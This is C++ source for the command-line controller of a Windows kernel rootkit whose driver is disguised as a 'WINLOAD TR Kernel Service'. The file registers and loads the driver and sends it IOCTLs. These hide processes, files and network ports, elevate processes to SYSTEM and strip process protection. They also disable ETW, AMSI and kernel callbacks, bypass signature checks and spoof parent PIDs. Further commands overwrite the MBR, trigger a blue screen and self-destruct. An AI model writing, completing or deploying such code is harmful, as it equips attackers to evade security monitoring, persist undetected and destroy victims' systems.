#include <windows.h>
#include <iostream>
#include <string>
#include <iomanip>
#include <vector>
#include <TlHelp32.h>
#include "ControlPipe.h"


// ============================================================================
// CONFIGURATION CONSTANTS
// ============================================================================
#define DEVICE_NAME L"\\\\.\\WINLOADTRSYS"
#define SERVICE_NAME L"WINLOADTRSYS"
#define DISPLAY_NAME L"WINLOAD TR Kernel Service"

BOOL DriverLoaded = FALSE;

// ============================================================================
// STRUCT DEFINITIONS & EXTERNAL C BOUNDARY INTERFACE
// ============================================================================
typedef enum _ProtectionType {
    ProtectionTypeNone = 0,
    ProtectionTypeLight = 1,
    ProtectionTypeFull = 2
} ProtectionType;

typedef enum _ProtectionSigner {
    ProtectionSignerNone = 0,
    ProtectionSignerAuthenticode = 1,
    ProtectionSignerCodeGen = 2,
    ProtectionSignerAntimalware = 3,
    ProtectionSignerLsa = 4,
    ProtectionSignerWindows = 5,
    ProtectionSignerWinTcb = 6,
    ProtectionSignerWinSystem = 7,
    ProtectionSignerApp = 8
} ProtectionSigner;

typedef struct _IoctlResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} IoctlResult;

typedef struct _HiddenPort {
    unsigned short Port;
    bool IsTcp;
} HiddenPort;

typedef struct _HiddenPortsResult {
    bool Success;
    HiddenPort Rules[64];
    char Message[256];
} HiddenPortsResult;

#pragma pack(push, 1)
typedef struct _HiddenProcess {
    DWORD Pid;           // 4 bytes
    char ImageName[16];  // Fixed to 16 bytes (15 chars + null terminator)
} HiddenProcess;

#define MAX_HIDDEN_PROCESSES 32

typedef struct _HIDDEN_PROCESS_DATA {
    ULONG Count;                        // 4 bytes
    HiddenProcess Processes[MAX_HIDDEN_PROCESSES]; // 2000 bytes
} HIDDEN_PROCESS_DATA; // Total size: 2004 bytes
#pragma pack(pop)


#pragma pack(push, 8) // Force x64 8-byte structure alignment packing

// Ensure this matches . driver's PAYLOAD_TYPE enum layout
typedef enum _PAYLOAD_TYPE {
    PayloadTypeNone = 0,
    PayloadTypeGeneric = 1
} PAYLOAD_TYPE;

typedef struct _HIDDEN_PROCESS {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImagePath[260]; // 260 wide characters
    PAYLOAD_TYPE PayloadType;
    BOOLEAN InUse;
} HIDDEN_PROCESS;

#pragma pack(pop)

// Updated to match the new dynamic buffer retrieval strategy
typedef struct _HiddenProcessesResult {
    bool Success;
    DWORD ErrorCode;
    char Message[256];
} HiddenProcessesResult;
typedef struct _KillProcessResult {
    bool Success;
    char Message[256];
} KillProcessResult;

typedef struct _VISIBLE_PROCESS_ENTRY {
    ULONG Pid;
    ULONG ParentPid;
    wchar_t ImageName[64];
} VISIBLE_PROCESS_ENTRY;

typedef struct _VISIBLE_PROCESS_DATA {
    ULONG Count;
    VISIBLE_PROCESS_ENTRY Processes[512];
} VISIBLE_PROCESS_DATA;

#pragma pack(push, 8)
typedef struct _USER_HIDDEN_FILE_ENTRY {
    wchar_t FilePath[260];
    BOOLEAN InUse;
} USER_HIDDEN_FILE_ENTRY;

typedef struct _HIDDEN_FILES_RESULT {
    bool Success;
    DWORD ErrorCode;
    char Message[256]; // <-- FIX: Add [256] array bounds size here
} HIDDEN_FILES_RESULT;
#pragma pack(pop)

#pragma pack(push, 1)
// Match the exact maximum path length used by . driver
#define MAX_PATH_CHARS 260 

typedef struct _USER_PATH_ENTRY {
    WCHAR path[MAX_PATH_CHARS];
    ULONG length;
} USER_PATH_ENTRY;

// Ensure this matches the exact maximum slots defined in . driver array template
#define MAX_HIDE_PATHS_SLOTS 10 

typedef struct _USER_HIDE_PATHS_ARRAY {
    USER_PATH_ENTRY entries[MAX_HIDE_PATHS_SLOTS];
    ULONG count;
} USER_HIDE_PATHS_ARRAY;
#pragma pack(pop)


// External linkage blocks binding back directly to . Setup.cpp routines
extern "C" {
    extern HANDLE g_DeviceHandle;
    extern bool g_IsConnected;

    IoctlResult HideProcess(int pid);
    IoctlResult ElevateProcess(int pid);
    IoctlResult UnprotectAll(void);
    IoctlResult SwapDriver(void);
    IoctlResult RestrictFile(int allowedPid, const wchar_t* filename);
    IoctlResult BypassIntegrity(const wchar_t* filename);
    IoctlResult ProtectFileAV(const wchar_t* filename);
    IoctlResult SetProtection(int pid, ProtectionType type, ProtectionSigner signer, bool audit);
    IoctlResult SpawnWithPpid(unsigned long parentPid, const wchar_t* path, const wchar_t* args, bool hide);
    IoctlResult KillEtw(void);
    IoctlResult KillAmsi(int pid);
    IoctlResult KillAllCallbacks(void);

    IoctlResult ForceUnloadDriver(const wchar_t* driverName);
    IoctlResult HidePort(unsigned short port, bool isTcp);
    IoctlResult UnhidePort(unsigned short port, bool isTcp);
    IoctlResult BlockIp(unsigned int ip, unsigned short port);
    IoctlResult UnblockIp(unsigned int ip, unsigned short port);

    HiddenPortsResult GetHiddenPorts(void);
    HiddenProcessesResult GetHiddenProcesses(void* outBuffer, int bufferSize);
    KillProcessResult KillHiddenProcess(unsigned int pid);
    HiddenProcessesResult GetVisibleProcesses(void* outBuffer, int bufferSize);
    IoctlResult UnhideProcessUser(int pid);
    HIDDEN_FILES_RESULT GetHiddenFilesList(void* outBuffer, int bufferSize);
    IoctlResult AddHiddenPathUser(const wchar_t* filename);
    IoctlResult RemoveHiddenPathUser(const wchar_t* filename);
    IoctlResult EnablePathFilterUser(void);
    IoctlResult DisablePathFilterUser(void);
}

// ============================================================================
// CONSOLE VIEW RENDERING & LOGGING HELPERS
// ============================================================================
void ShowUsage() {
    std::cout << "\n=============================================\n";
    std::cout << "        CONTROL CENTER         \n";
    std::cout << "=============================================\n";
    std::cout << "Usage:\n";
    std::cout << "  Control.exe --hide-proc <pid>\n";
    std::cout << "  Control.exe --elevate <pid>\n";
    std::cout << "  Control.exe --set-ppl <pid> <type> <signer> (e.g. 1 3 for Light Antimalware)\n";
    std::cout << "  Control.exe --unprotect-all\n";
    std::cout << "  Control.exe --restrict-file <pid> <filename>\n";
    std::cout << "  Control.exe --protect-file-av <filename>\n";
    std::cout << "  Control.exe --bypass-integrity <filename>\n";
    std::cout << "  Control.exe --spawn-ppid <parent_pid> <exe_path> <hide_0_or_1>\n";
    std::cout << "  Control.exe --kill-etw\n";
    std::cout << "  Control.exe --kill-callbacks\n";
    std::cout << "  Control.exe --hide-port <port> <tcp_1_or_udp_0>\n";
    std::cout << "  Control.exe --unhide-port <port> <tcp_1_or_udp_0>\n";
    std::cout << "  Control.exe --list-hidden\n";
    std::cout << "  Control.exe --list-ports\n";
    std::cout << "  Control.exe --kill-hidden <pid>\n";
    std::cout << "  Control.exe --block-ip <ip_int> <port>\n";
    std::cout << "  Control.exe --unblock-ip <ip_int> <port>\n";
    std::cout << "  Control.exe --unload-driver <driver_name>\n";
	std::cout << "  Control.exe --list-all  (List all processes.)\n";
    std::cout << "  Control.exe --unhide-proc <pid>\n";
	std::cout << "  Control.exe --list-files (List Hidden Files.)\n";
	std::cout << "  Control.exe --find-proc notepad.exe\n";
	std::cout << "  Control.exe --run-watchdog\n";
	std::cout << "  Control.exe --system-reboot\n";
	std::cout << "  Control.exe --self-destruct\n";
	std::cout << "  Control.exe --overwrite-mbr\n";
	std::cout << "  Control.exe --trigger-bsod\n";
	std::cout << "  Control.exe --uninstall\n";
    std::cout << "=============================================\n\n";
}

#define CHAOS_LIST_HIDDEN_PROCESSES \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x501, METHOD_BUFFERED, FILE_ANY_ACCESS)

void HandleResult(IoctlResult res) {
    if (res.Success) {
        std::cout << "[+] Success: " << res.Message << "\n";
    }
    else {
        std::cerr << "[-] Failure: " << res.Message << " (Error code: 0x" << std::hex << res.ErrorCode << ")\n";
    }
}

// ============================================================================
// DRIVER PIPELINE CONFIGURATION & DEPLOYMENT LAYER
// ============================================================================
bool InitializeDriverPipeline() {
    // 1. Check if the driver is already active/loaded by probing the device symbolic link
    g_DeviceHandle = CreateFileW(
        DEVICE_NAME,
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (g_DeviceHandle != INVALID_HANDLE_VALUE) {
        std::cout << "[+] Connection established. Driver is already running.\n";
        g_IsConnected = true;
        return true;
    }

    DWORD lastError = GetLastError();

    if (lastError == ERROR_ACCESS_DENIED) {
        std::cout << "[-] Driver interface exists but access was restricted. Please run as Administrator.\n";
        return false;
    }

    // 2. The driver is not running or missing, proceed with installation
    if (lastError == ERROR_FILE_NOT_FOUND) {
        std::cout << "[*] Driver device not found. Initiating registration sequence...\n";

        std::wstring driverPath;
        std::wcout << L"Enter the absolute path to your compiled .sys driver file: ";
        std::getline(std::wcin, driverPath);

        if (driverPath.empty()) {
            std::wcerr << L"[-] Error: Path cannot be empty.\n";
            return false;
        }

        // Open Service Control Manager
        SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
        if (!hSCM) {
            std::cerr << "[-] Failed to open SCM. Run as Administrator. Error: " << GetLastError() << "\n";
            return false;
        }

        // Create the Service Registry entry
        SC_HANDLE hService = CreateServiceW(
            hSCM, SERVICE_NAME, DISPLAY_NAME, SERVICE_ALL_ACCESS,
            SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START, SERVICE_ERROR_NORMAL,
            driverPath.c_str(), NULL, NULL, NULL, NULL, NULL
        );

        if (!hService) {
            DWORD error = GetLastError();
            if (error == ERROR_SERVICE_EXISTS) {
                hService = OpenServiceW(hSCM, SERVICE_NAME, SERVICE_ALL_ACCESS);
            }
            else {
                std::cerr << "[-] Failed to register kernel service. Error: " << error << "\n";
                CloseServiceHandle(hSCM);
                return false;
            }
        }

        // Start the Driver Service
        std::cout << "[*] Loading driver into the kernel space...\n";
        if (!StartServiceW(hService, 0, NULL)) {
            DWORD error = GetLastError();
            if (error != ERROR_SERVICE_ALREADY_RUNNING) {
                std::cerr << "[-] Failed to load driver binary. Error: " << error << "\n";
                CloseServiceHandle(hService);
                CloseServiceHandle(hSCM);
                return false;
            }
        }

        CloseServiceHandle(hService);
        CloseServiceHandle(hSCM);

        // Crucial step: Re-open and lock the global handle now that the driver service is running!
        g_DeviceHandle = CreateFileW(
            DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL,
            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL
        );

        if (g_DeviceHandle == INVALID_HANDLE_VALUE) {
            std::cerr << "[-] Driver loaded but could not open communication handle. Error: " << GetLastError() << "\n";
            return false;
        }

        g_IsConnected = true;
        std::cout << "[+] Driver loaded and initialized successfully!\n";
        return true;
    }

    std::cerr << "[-] Unexpected interface detection state. Error: " << lastError << "\n";
    return false;
}
DWORD GetProcessIdByName(const wchar_t* processName) {
    DWORD pid = 0;

    // =========================================================================
    // PATH 1: USE THE DRIVER TO ENUMERATE PROCESSES (If Loaded)
    // =========================================================================
    if (DriverLoaded == TRUE) {
        int size = sizeof(VISIBLE_PROCESS_DATA);
        void* rawBuffer = malloc(size);

        if (rawBuffer) {
            memset(rawBuffer, 0, size);
            HiddenProcessesResult res = GetVisibleProcesses(rawBuffer, size);

            if (res.Success) {
                auto* data = reinterpret_cast<VISIBLE_PROCESS_DATA*>(rawBuffer);

                // This single loop now seamlessly inspects standard and unlinked processes!
                for (ULONG i = 0; i < data->Count; i++) {
                    if (_wcsicmp(data->Processes[i].ImageName, processName) == 0) {
                        pid = static_cast<DWORD>(data->Processes[i].Pid);

                        wchar_t msgBuffer[256];
                        swprintf_s(msgBuffer, L"Success (Driver Kernel Engine):\nFound Process: %s\nPID: %lu",
                            data->Processes[i].ImageName, pid);
                        MessageBoxW(NULL, msgBuffer, L"Process Located", MB_OK | MB_ICONINFORMATION);
                        break;
                    }
                }
            }
            free(rawBuffer);
        }

        // FORK-BOMB PROTECTION: If the driver is loaded, trust its unified snapshot completely.
        if (pid == 0) {
            wchar_t warnBuffer[256];
            swprintf_s(warnBuffer, L"The target process '%s' was not found in standard or hidden pools.", processName);
            MessageBoxW(NULL, warnBuffer, L"Driver Path Notification", MB_OK | MB_ICONWARNING);
        }
        return pid;
    }

    // =========================================================================
    // PATH 2: USER-MODE FALLBACK (Only triggers if the driver is NOT loaded)
    // =========================================================================
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (snapshot != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W processEntry;
        processEntry.dwSize = sizeof(processEntry);

        if (Process32FirstW(snapshot, &processEntry)) {
            do {
                if (_wcsicmp(processEntry.szExeFile, processName) == 0) {
                    pid = processEntry.th32ProcessID;

                    wchar_t msgBuffer[256];
                    swprintf_s(msgBuffer, L"Success (Fallback Path):\nFound Process: %s\nPID: %lu",
                        processEntry.szExeFile, pid);
                    MessageBoxW(NULL, msgBuffer, L"Process Located", MB_OK | MB_ICONINFORMATION);
                    break;
                }
            } while (Process32NextW(snapshot, &processEntry));
        }
        CloseHandle(snapshot);
    }

    return pid;
}

// ============================================================================
// MAIN CLI ENGINE
// ============================================================================
int main(int argc, char* argv[]) {


    std::cout << "[*] Initializing communication sequence...\n";
	g_ControlPipeConnected = CheckControlPipe();
    if (g_ControlPipeConnected == TRUE) {
        std::cout << "[+] Control pipe is available for command dispatch.\n";
    }
    g_DeviceHandle = CreateFileW(DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (g_DeviceHandle == INVALID_HANDLE_VALUE) {
        DWORD err = GetLastError();
        if (err == ERROR_FILE_NOT_FOUND) {
            std::cout << "[!] Driver interface missing.\n";
            //if (!InitializeDriverPipeline()) {
            //    std::cerr << "[-] Critical Error: Driver initialization abandoned.\n";
            //    return 1;
            //}
        }
        else {
            std::cerr << "[-] Handle error allocation failure code: " << err << "\n";
        }
    }
    else {
        g_IsConnected = true;
		DriverLoaded = TRUE;
        std::cout << "[+] Interface connection stabilized natively.\n";
    }

    if (argc < 2) {
        ShowUsage();
        if (g_IsConnected) CloseHandle(g_DeviceHandle);
        return 1;
    }
    std::string command = argv[1];
    if (command == "--hide-proc" && argc == 3) {
        int pid = std::stoi(argv[2]);
        std::cout << "[] Sending request to hide PID: " << pid << "...\n";
        HandleResult(HideProcess(pid));
    }
    else if (command == "--run-watchdog")
    {
        DispatchControlCommand(ControlCommand::Watchdog);
    }
    else if (command == "--system-reboot")
    {
        DispatchControlCommand(ControlCommand::Reboot);
    }
    else if (command == "--uninstall")
    {
        DispatchControlCommand(ControlCommand::Uninstall);
    }
    else if(command == "--self-destruct")
    {
        DispatchControlCommand(ControlCommand::SelfDestruct);
    }
    else if (command == "--overwrite-mbr")
    {
        DispatchControlCommand(ControlCommand::OverWriteMbr);
	}
    else if(command == "--trigger-bsod")
    {
        DispatchControlCommand(ControlCommand::TriggerBSOD);
    }

    if(DriverLoaded == FALSE)
    {
        if (g_IsConnected && g_DeviceHandle != INVALID_HANDLE_VALUE) {
            CloseHandle(g_DeviceHandle);
        }
        return 0;
	}
    else if (command == "--find-proc" && argc == 3) {
        std::string targetNameAnsi = argv[2];
        std::cout << "[*] Sending query request to find process: " << targetNameAnsi << "...\n";

        // Convert ANSI argument string to Wide String for GetProcessIdByName
        int wchars_num = MultiByteToWideChar(CP_ACP, 0, targetNameAnsi.c_str(), -1, NULL, 0);
        wchar_t* wTargetName = new wchar_t[wchars_num];
        MultiByteToWideChar(CP_ACP, 0, targetNameAnsi.c_str(), -1, wTargetName, wchars_num);

        // Invoke . fixed process location routine
        DWORD resolvedPid = GetProcessIdByName(wTargetName);

        if (resolvedPid != 0) {
            std::cout << "[+] Operation completed. Target mapped to PID: " << resolvedPid << "\n";
        }
        else {
            std::cout << "[-] Operation completed. Target process could not be verified.\n";
        }

        delete[] wTargetName;
    }
    else if (command == "--unhide-proc" && argc == 3) {
        int pid = std::stoi(argv[2]);
        std::cout << "[*] Sending request to restore active links for PID: " << pid << "...\n";
        HandleResult(UnhideProcessUser(pid));
    }

    else if (command == "--list-hidden") {
        std::cout << "[*] Fetching list of hidden processes from heap...\n";

        // Statically use the absolute correct structure layout footprint size
        int bufferSize = sizeof(HIDDEN_PROCESS) * MAX_HIDDEN_PROCESSES; // Evaluates to exactly 2004

        void* rawBuffer = malloc(bufferSize);
        if (rawBuffer) {
            memset(rawBuffer, 0, bufferSize);

            // Call the Setup.cpp driver routine passing our clean 2004-byte buffer block
            HiddenProcessesResult res = GetHiddenProcesses(rawBuffer, bufferSize);

            if (res.Success) {
                // Cast the raw buffer to a flat array of our structures
                HIDDEN_PROCESS* processList = reinterpret_cast<HIDDEN_PROCESS*>(rawBuffer);

                std::cout << "[+] Active Hidden Processes (Probing 32 slots):\n";
                ULONG processedCount = 0;

                for (int i = 0; i < MAX_HIDDEN_PROCESSES; i++) {
                    // Check the driver's native boolean flag to see if the slot contains data
                    if (processList[i].InUse && processList[i].Pid != 0) {
                        std::wcout << L"    -> PID: " << processList[i].Pid
                            << L" | Parent: " << processList[i].ParentPid
                            << L" | Path: " << processList[i].ImagePath << L"\n";
                        processedCount++;
                    }
                }

                if (processedCount == 0) {
                    std::cout << "    [*] No hidden processes currently recorded by driver.\n";
                }
            }
            else {
                std::cerr << "[-] Heap extraction failed: " << res.Message << " (Code: " << res.ErrorCode << ")\n";
            }
            free(rawBuffer);
        }
    }
    else if (command == "--list-all") {
        std::cout << "[*] Extracting full baseline system process table from kernel snapshot...\n";

        int size = sizeof(VISIBLE_PROCESS_DATA);
        void* rawBuffer = malloc(size);

        if (rawBuffer) {
            memset(rawBuffer, 0, size);
            HiddenProcessesResult res = GetVisibleProcesses(rawBuffer, size);

            if (res.Success) {
                auto* data = reinterpret_cast<VISIBLE_PROCESS_DATA*>(rawBuffer);
                std::cout << "[+] Enumerated " << data->Count << " system processes:\n";

                for (ULONG i = 0; i < data->Count; i++) {
                    std::wcout << L"    -> PID: " << data->Processes[i].Pid
                        << L" | PPID: " << data->Processes[i].ParentPid
                        << L" | Name: " << data->Processes[i].ImageName << L"\n";
                }
            }
            else {
                std::cerr << "[-] Snapshot generation failed. Code: " << GetLastError() << "\n";
            }
            free(rawBuffer);
        }
    }
    else if (command == "--list-ports") {
        std::cout << "[] Fetching hidden network port filtering tables...\n";
        HiddenPortsResult res = GetHiddenPorts();
        if (res.Success) {
            std::cout << "[+] Active Hidden Ports:\n";
            for (int i = 0; i < 64; i++) {
                if (res.Rules[i].Port != 0) {
                    std::cout << "    -> Port: " << res.Rules[i].Port
                        << " | Protocol: " << (res.Rules[i].IsTcp ? "TCP" : "UDP") << "\n";
                }
            }
        }
        else {
            std::cerr << "[-] Failed to fetch hidden port list: " << res.Message << "\n";
        }
    }
    else if (command == "--kill-hidden" && argc == 3) {
        unsigned int pid = (unsigned int)std::stoul(argv[2]);
        std::cout << "[] Requesting termination of hidden PID: " << pid << "...\n";
        KillProcessResult res = KillHiddenProcess(pid);
        if (res.Success) {
            std::cout << "[+] Success: " << res.Message << "\n";
        }
        else {
            std::cerr << "[-] Failure: " << res.Message << "\n";
        }
    }
    else if (command == "--elevate" && argc == 3) {
        int pid = std::stoi(argv[2]);
        std::cout << "[*] Requesting SYSTEM elevation for PID: " << pid << "...\n";
        HandleResult(ElevateProcess(pid));
    }
    else if (command == "--set-ppl" && argc == 5) {
        int pid = std::stoi(argv[2]);
        ProtectionType type = (ProtectionType)std::stoi(argv[3]);
        ProtectionSigner signer = (ProtectionSigner)std::stoi(argv[4]);
        std::cout << "[] Setting execution token protection for PID: " << pid << "\n";
        HandleResult(SetProtection(pid, type, signer, false));
    }
    else if (command == "--unprotect-all") {
        std::cout << "[] Clearing protection masks...\n";
        HandleResult(UnprotectAll());
    }
    else if (command == "--restrict-file" && argc == 4) {
        int pid = std::stoi(argv[2]);
        std::string filename = argv[3];
        std::wstring wFilename(filename.begin(), filename.end());
        std::cout << "[*] Restricting file subsystem access to PID: " << pid << "\n";
        HandleResult(RestrictFile(pid, wFilename.c_str()));
    }
    else if (command == "--protect-file-av" && argc == 3) {
        std::string filename = argv[2];
        std::wstring wFilename(filename.begin(), filename.end());
        std::cout << "[*] Stripping AV verification scopes for target...\n";
        HandleResult(ProtectFileAV(wFilename.c_str()));
    }
    else if (command == "--bypass-integrity" && argc == 3) {
        std::string filename = argv[2];
        std::wstring wFilename(filename.begin(), filename.end());
        std::cout << "[] Overriding system digital execution catalog signature for: " << filename << "\n";
        HandleResult(BypassIntegrity(wFilename.c_str()));
    }
    else if (command == "--kill-etw") {
        std::cout << "[] Suspending instrumentation tracking subsystems...\n";
        HandleResult(KillEtw());
    }
    else if (command == "--kill-callbacks") {
        std::cout << "[*] Stripping telemetry infrastructure notification nodes...\n";
        HandleResult(KillAllCallbacks());
    }
    else if (command == "--hide-port" && argc == 4) {
        unsigned short port = (unsigned short)std::stoi(argv[2]);
        bool isTcp = (std::stoi(argv[3]) == 1);
        std::cout << "[*] Obfuscating connection state parameters...\n";
        HandleResult(HidePort(port, isTcp));
    }
    else if (command == "--unhide-port" && argc == 4) {
        unsigned short port = (unsigned short)std::stoi(argv[2]);
        bool isTcp = (std::stoi(argv[3]) == 1);
        std::cout << "[*] Exposing target ports back to standard network lists...\n";
        HandleResult(UnhidePort(port, isTcp));
    }
    else if (command == "--block-ip" && argc == 4) {
        unsigned int ip = (unsigned int)std::stoul(argv[2]);
        unsigned short port = (unsigned short)std::stoi(argv[3]);
        std::cout << "[*] Instructing network context engine to drop inbound IP frames...\n";
        HandleResult(BlockIp(ip, port));
    }
    else if (command == "--unblock-ip" && argc == 4) {
        unsigned int ip = (unsigned int)std::stoul(argv[2]);
        unsigned short port = (unsigned short)std::stoi(argv[3]);
        std::cout << "[*] Removing firewall drop blocks for target IP...\n";
        HandleResult(UnblockIp(ip, port));
    }
    else if (command == "--unload-driver" && argc == 3) {
        std::string driverName = argv[2];
        std::wstring wDriverName(driverName.begin(), driverName.end());
        std::cout << "[*] Dispatching emergency service tear down command...\n";
        HandleResult(ForceUnloadDriver(wDriverName.c_str()));
    }
    else if (command == "--spawn-ppid" && argc == 5) {
        unsigned long parentPid = std::stoul(argv[2]);
        std::string path = argv[3];
        std::wstring wPath(path.begin(), path.end());
        bool hide = (std::stoi(argv[4]) == 1);
        std::cout << "[*] Processing execution spoof request for path via wrapped IOCTL...\n";
        HandleResult(SpawnWithPpid(parentPid, wPath.c_str(), NULL, hide));
    }
    else {
        ShowUsage();
    }
    if (g_IsConnected && g_DeviceHandle != INVALID_HANDLE_VALUE) {
        CloseHandle(g_DeviceHandle);
    }
    return 0;
}